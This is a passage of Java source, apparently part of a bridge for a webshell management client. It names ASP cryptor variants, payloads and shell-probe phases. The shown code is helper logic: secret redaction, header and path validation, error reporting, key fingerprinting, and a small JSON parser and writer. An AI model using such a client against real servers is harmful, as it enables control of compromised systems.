            return "asp".equals(container) && ("aspxorbase64".equals(c) || "aspxorraw".equals(c) || "aspbase64".equals(c) || "aspevalbase64".equals(c) || "aspraw".equals(c));
        }
        return false;
    }

    private static String normalizeContainer(String value) {
        String text = value == null ? "" : value.trim().toLowerCase(Locale.ROOT);
        while (text.startsWith(".")) text = text.substring(1);
        return text;
    }

    private static void setSuffix(Cryption cryption, String suffix) throws Exception {
        Class<?> type = cryption.getClass();
        while (type != null) {
            try {
                Field field = type.getDeclaredField("suffix");
                field.setAccessible(true);
                field.set(cryption, suffix);
                return;
            } catch (NoSuchFieldException ignored) {
                type = type.getSuperclass();
            }
        }
        util.functions.setObjectProperty(cryption, "suffix", suffix);
    }

    // ---------------- value helpers ----------------

    private static final class BridgeError extends Exception {
        final String phase;
        final String code;
        final String message;
        final String javaError;

        BridgeError(String phase, String code, String message, String javaError) {
            super(message);
            this.phase = phase;
            this.code = code;
            this.message = message == null ? "" : message;
            this.javaError = javaError == null ? "" : javaError;
        }
    }

    private static void resetSecrets() {
        SECRETS.clear();
    }

    private static void registerSecret(String value) {
        if (value != null && !value.isEmpty()) SECRETS.add(value);
    }

    private static String redact(String text) {
        if (text == null || text.isEmpty()) return "";
        String out = text;
        for (int i = 0; i < SECRETS.size(); i++) {
            String secret = SECRETS.get(i);
            if (secret == null || secret.isEmpty()) continue;
            if (secret.length() >= 4) {
                out = out.replace(secret, "***");
            } else {
                out = replaceToken(out, secret);
            }
        }
        return out;
    }

    // Short secrets would mangle unrelated words if replaced globally; only replace
    // them when they stand alone as a token.
    private static String replaceToken(String text, String token) {
        StringBuilder out = new StringBuilder(text.length());
        int index = 0;
        while (index < text.length()) {
            int found = text.indexOf(token, index);
            if (found < 0) { out.append(text.substring(index)); break; }
            boolean leftOk = found == 0 || !isWordChar(text.charAt(found - 1));
            int end = found + token.length();
            boolean rightOk = end >= text.length() || !isWordChar(text.charAt(end));
            if (leftOk && rightOk) {
                out.append(text, index, found).append("***");
                index = end;
            } else {
                out.append(text, index, found + 1);
                index = found + 1;
            }
        }
        return out.toString();
    }

    private static boolean isWordChar(char c) {
        return (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9') || c == '_';
    }

    private static String truncate(String text, int max) {
        if (text == null) return "";
        if (text.length() <= max) return text;
        return text.substring(0, max) + "...[truncated " + (text.length() - max) + " chars]";
    }

    private static String describe(Throwable error) {
        if (error == null) return "";
        StringBuilder builder = new StringBuilder();
        Throwable current = error;
        for (int depth = 0; current != null && depth < 4; depth++) {
            if (depth > 0) builder.append(" <- ");
            builder.append(current.getClass().getSimpleName());
            String message = current.getMessage();
            if (message != null && !message.isEmpty()) builder.append(": ").append(message);
            Throwable cause = current.getCause();
            if (cause == current) break;
            current = cause;
        }
        return truncate(redact(builder.toString()), MAX_ERROR);
    }

    private static void validateSecretValue(String value, String name) throws BridgeError {
        if (value == null) return;
        if (value.length() > 512) throw new BridgeError("configure", "invalid_options", name + " 长度不能超过 512", "");
        if (value.indexOf('\r') >= 0 || value.indexOf('\n') >= 0 || value.indexOf('\0') >= 0) {
            throw new BridgeError("configure", "invalid_options", name + " 不允许包含换行或 NUL", "");
        }
    }

    private static void validatePath(String path) throws BridgeError {
        if (path == null || path.trim().isEmpty()) throw new BridgeError("configure", "invalid_options", "path 不能为空", "");
        if (path.length() > 4096 || path.indexOf('\0') >= 0 || path.indexOf('\r') >= 0 || path.indexOf('\n') >= 0) {
            throw new BridgeError("configure", "invalid_options", "path 格式不合法", "");
        }
    }

    private static boolean containsControl(String text) {
        for (int i = 0; i < text.length(); i++) {
            char c = text.charAt(i);
            if (c < 0x20 || c == 0x7f) return true;
        }
        return false;
    }

    private static boolean hasHeaderNameBreaker(String name) {
        for (int i = 0; i < name.length(); i++) {
            char c = name.charAt(i);
            if (c <= 0x20 || c == 0x7f || c == ':' || c == '(' || c == ')' || c == ',' || c == '/' || c == ';' || c == '<' || c == '=' || c == '>' || c == '?' || c == '@' || c == '[' || c == '\\' || c == ']' || c == '{' || c == '}' || c == '"') return true;
        }
        return false;
    }

    private static boolean hasHeaderValueBreaker(String value) {
        if (value == null) return false;
        for (int i = 0; i < value.length(); i++) {
            char c = value.charAt(i);
            if (c == '\r' || c == '\n' || c == '\0' || (c < 0x20 && c != '\t') || c == 0x7f) return true;
        }
        return false;
    }

    private static String canonical(String value) {
        if (value == null) return "";
        StringBuilder builder = new StringBuilder(value.length());
        String lower = value.toLowerCase(Locale.ROOT);
        for (int i = 0; i < lower.length(); i++) {
            char c = lower.charAt(i);
            if ((c >= 'a' && c <= 'z') || (c >= '0' && c <= '9')) builder.append(c);
        }
        return builder.toString();
    }

    private static int timeoutMillis(double seconds) {
        long ms = Math.round(seconds * 1000.0);
        if (ms < 1L) ms = 1L;
        if (ms > 120000L) ms = 120000L;
        return (int) ms;
    }

    private static String payloadOf(ShellRequest sr, Map<String, Object> req) {
        if (sr != null && sr.payloadName != null && !sr.payloadName.isEmpty()) return sr.payloadName;
        return str(req, "payload", "");
    }

    private static String cryptorOf(ShellRequest sr, Map<String, Object> req) {
        if (sr != null && sr.cryptorName != null && !sr.cryptorName.isEmpty()) return sr.cryptorName;
        return str(req, "cryptor", "");
    }

    private static Map<String, Object> okResult(String operation) {
        Map<String, Object> out = new LinkedHashMap<String, Object>();
        out.put("ok", Boolean.TRUE);
        out.put("status", "ok");
        out.put("operation", operation);
        return out;
    }

    private static Map<String, Object> errorResult(String operation, String phase, String code, String message, String javaError, String keyFp, String payload, String cryptor) {
        String status = errorStatus(operation, phase, code);
        Map<String, Object> out = new LinkedHashMap<String, Object>();
        out.put("ok", Boolean.FALSE);
        out.put("status", status);
        out.put("operation", operation);
        if ("probe".equals(operation)) out.put("connected", Boolean.FALSE);
        out.put("phase", phase == null ? "configure" : phase);
        out.put("code", code == null || code.isEmpty() ? "protocol_error" : code);
        out.put("error", truncate(redact(message), MAX_ERROR));
        String safeJava = truncate(redact(javaError), MAX_ERROR);
        if (!safeJava.isEmpty()) out.put("java_error", safeJava);
        if (keyFp != null && !keyFp.isEmpty()) out.put("key_fingerprint", keyFp);
        if (payload != null && !payload.isEmpty()) out.put("payload", payload);
        if (cryptor != null && !cryptor.isEmpty()) out.put("cryptor", cryptor);
        return out;
    }

    private static String errorStatus(String operation, String phase, String code) {
        if ("probe".equals(operation) && isProtocolPhase(phase)) return "protocol_error";
        return code == null || code.isEmpty() ? "protocol_error" : code;
    }

    private static boolean isProtocolPhase(String phase) {
        return "cryptor_init".equals(phase) || "cryptor_check".equals(phase) || "payload_init".equals(phase)
            || "payload_test".equals(phase) || "basics_info".equals(phase) || "alive".equals(phase);
    }

    // ---------------- crypto helpers ----------------

    static String keyFingerprint(String secretKey) {
        if (secretKey == null || secretKey.isEmpty()) return "";
        try {
            String keyX = md5Hex(secretKey.getBytes(StandardCharsets.UTF_8)).substring(0, 16);
            return sha256Hex(keyX.getBytes(StandardCharsets.UTF_8)).substring(0, 16);
        } catch (Throwable t) {
            return "";
        }
    }

    static String md5Hex(byte[] data) throws Exception {
        MessageDigest digest = MessageDigest.getInstance("MD5");
        return hex(digest.digest(data));
    }

    static String sha256Hex(byte[] data) {
        try {
            MessageDigest digest = MessageDigest.getInstance("SHA-256");
            return hex(digest.digest(data));
        } catch (Throwable t) {
            return "";
        }
    }

    private static String hex(byte[] bytes) {
        StringBuilder builder = new StringBuilder(bytes.length * 2);
        for (int i = 0; i < bytes.length; i++) {
            int value = bytes[i] & 0xff;
            if (value < 16) builder.append('0');
            builder.append(Integer.toHexString(value));
        }
        return builder.toString();
    }

    // ---------------- request field helpers ----------------

    private static String str(Map<String, Object> map, String key, String def) {
        if (map == null) return def;
        Object value = map.get(key);
        if (value == null) return def;
        if (value instanceof String) return (String) value;
        return String.valueOf(value);
    }

    private static boolean bool(Map<String, Object> map, String key, boolean def) {
        if (map == null) return def;
        Object value = map.get(key);
        if (value instanceof Boolean) return ((Boolean) value).booleanValue();
        if (value instanceof String) {
            String text = ((String) value).trim().toLowerCase(Locale.ROOT);
            if ("true".equals(text) || "1".equals(text) || "yes".equals(text) || "on".equals(text)) return true;
            if ("false".equals(text) || "0".equals(text) || "no".equals(text) || "off".equals(text)) return false;
        }
        return def;
    }

    private static double num(Map<String, Object> map, String key, double def) {
        if (map == null) return def;
        Object value = map.get(key);
        if (value instanceof Number) return ((Number) value).doubleValue();
        if (value instanceof String) {
            try {
                return Double.parseDouble(((String) value).trim());
            } catch (Throwable ignored) {
            }
        }
        return def;
    }

    // ---------------- minimal JSON parser/writer ----------------

    static final class Json {
        private final String text;
        private int pos;

        private Json(String text) {
            this.text = text;
        }

        static Object parse(String text) {
            if (text == null) throw new IllegalArgumentException("empty JSON");
            Json parser = new Json(text);
            parser.skip();
            Object value = parser.readValue();
            parser.skip();
            if (parser.pos != text.length()) throw new IllegalArgumentException("unexpected trailing JSON data");
            return value;
        }

        private IllegalArgumentException fail(String message) {
            return new IllegalArgumentException(message + " at offset " + pos);
        }

        private void skip() {
            while (pos < text.length()) {
                char c = text.charAt(pos);
                if (c == ' ' || c == '\t' || c == '\n' || c == '\r') pos++;
                else break;
            }
        }

        private Object readValue() {
            skip();
            if (pos >= text.length()) throw fail("unexpected end of JSON");
            char c = text.charAt(pos);
            if (c == '{') return readObject();
            if (c == '[') return readArray();
            if (c == '"') return readString();
            if (c == 't') { expectLiteral("true"); return Boolean.TRUE; }
            if (c == 'f') { expectLiteral("false"); return Boolean.FALSE; }
            if (c == 'n') { expectLiteral("null"); return null; }
            return readNumber();
        }

        private void expectLiteral(String literal) {
            if (!text.startsWith(literal, pos)) throw fail("invalid JSON literal");
            pos += literal.length();
        }

        private Map<String, Object> readObject() {
            Map<String, Object> out = new LinkedHashMap<String, Object>();
            pos++; // {
            skip();
            if (pos < text.length() && text.charAt(pos) == '}') { pos++; return out; }
            while (true) {
                skip();
                if (pos >= text.length() || text.charAt(pos) != '"') throw fail("expected object key");
                String key = readString();
                skip();
                if (pos >= text.length() || text.charAt(pos) != ':') throw fail("expected ':'");
                pos++;
                out.put(key, readValue());
                skip();
                if (pos >= text.length()) throw fail("unterminated object");
                char c = text.charAt(pos);
                if (c == ',') { pos++; continue; }
                if (c == '}') { pos++; return out; }
                throw fail("expected ',' or '}'");
            }
        }

        private List<Object> readArray() {
            List<Object> out = new ArrayList<Object>();
            pos++; // [
            skip();
            if (pos < text.length() && text.charAt(pos) == ']') { pos++; return out; }
            while (true) {
                out.add(readValue());
                skip();
                if (pos >= text.length()) throw fail("unterminated array");
                char c = text.charAt(pos);
                if (c == ',') { pos++; continue; }
                if (c == ']') { pos++; return out; }
                throw fail("expected ',' or ']'");
            }
        }

        private String readString() {
            pos++; // opening quote
            StringBuilder builder = new StringBuilder();
            while (pos < text.length()) {
                char c = text.charAt(pos++);
                if (c == '"') return builder.toString();
                if (c == '\\') {
                    if (pos >= text.length()) throw fail("unterminated escape");
                    char esc = text.charAt(pos++);
                    if (esc == '"') builder.append('"');
                    else if (esc == '\\') builder.append('\\');
                    else if (esc == '/') builder.append('/');
                    else if (esc == 'b') builder.append('\b');
                    else if (esc == 'f') builder.append('\f');
                    else if (esc == 'n') builder.append('\n');
                    else if (esc == 'r') builder.append('\r');
                    else if (esc == 't') builder.append('\t');
                    else if (esc == 'u') {
                        if (pos + 4 > text.length()) throw fail("bad unicode escape");
                        String hexText = text.substring(pos, pos + 4);
                        pos += 4;
                        try {
                            builder.append((char) Integer.parseInt(hexText, 16));
                        } catch (NumberFormatException e) {
                            throw fail("bad unicode escape");
                        }
                    } else {
                        throw fail("unsupported escape");
                    }
                } else if (c < 0x20) {
                    throw fail("raw control character in string");
                } else {
                    builder.append(c);
                }
            }
            throw fail("unterminated string");
        }

        private Object readNumber() {
            int start = pos;
            boolean isFloat = false;
            while (pos < text.length()) {
                char c = text.charAt(pos);
                if (c == '-' || c == '+' || (c >= '0' && c <= '9')) { pos++; }
                else if (c == '.' || c == 'e' || c == 'E') { isFloat = true; pos++; }
                else break;
            }
            if (start == pos) throw fail("invalid JSON value");
            String token = text.substring(start, pos);
            try {
                if (isFloat) return Double.valueOf(token);
                return Long.valueOf(token);
            } catch (NumberFormatException e) {
                try {
                    return Double.valueOf(token);
                } catch (NumberFormatException e2) {
                    throw fail("invalid number");
                }
            }
        }

        static String stringify(Object value) {
            StringBuilder builder = new StringBuilder();
            write(builder, value);
            return builder.toString();
        }

        private static void write(StringBuilder out, Object value) {
            if (value == null) { out.append("null"); return; }
            if (value instanceof String) { writeString(out, (String) value); return; }
            if (value instanceof Boolean) { out.append(((Boolean) value).booleanValue() ? "true" : "false"); return; }
            if (value instanceof Number) {
                if (value instanceof Double || value instanceof Float) {
                    double d = ((Number) value).doubleValue();
                    if (Double.isNaN(d) || Double.isInfinite(d)) out.append("null");
                    else if (d == Math.rint(d) && Math.abs(d) < 1.0e15) out.append((long) d);
                    else out.append(Double.toString(d));
                } else {
                    out.append(value.toString());
                }
                return;
            }
            if (value instanceof Map) {
                out.append('{');
                boolean first = true;
                for (Map.Entry<?, ?> entry : ((Map<?, ?>) value).entrySet()) {
                    if (!first) out.append(',');
                    first = false;
                    writeString(out, String.valueOf(entry.getKey()));
                    out.append(':');
                    write(out, entry.getValue());
                }
                out.append('}');
                return;
            }
            if (value instanceof Iterable) {
                out.append('[');
                boolean first = true;
                for (Object item : (Iterable<?>) value) {
                    if (!first) out.append(',');
                    first = false;
                    write(out, item);
                }
                out.append(']');
                return;
            }
            writeString(out, String.valueOf(value));
        }

        private static void writeString(StringBuilder out, String text) {
            out.append('"');
            for (int i = 0; i < text.length(); i++) {
                char c = text.charAt(i);
                if (c == '"') out.append("\\\"");
                else if (c == '\\') out.append("\\\\");
                else if (c == '\b') out.append("\\b");
                else if (c == '\f') out.append("\\f");
                else if (c == '\n') out.append("\\n");
                else if (c == '\r') out.append("\\r");
                else if (c == '\t') out.append("\\t");
                else if (c < 0x20) {
                    String hexText = Integer.toHexString((int) c);
                    out.append("\\u");
                    for (int pad = hexText.length(); pad < 4; pad++) out.append('0');
                    out.append(hexText);
                } else {
                    out.append(c);
                }
            }
            out.append('"');
        }
    }
}
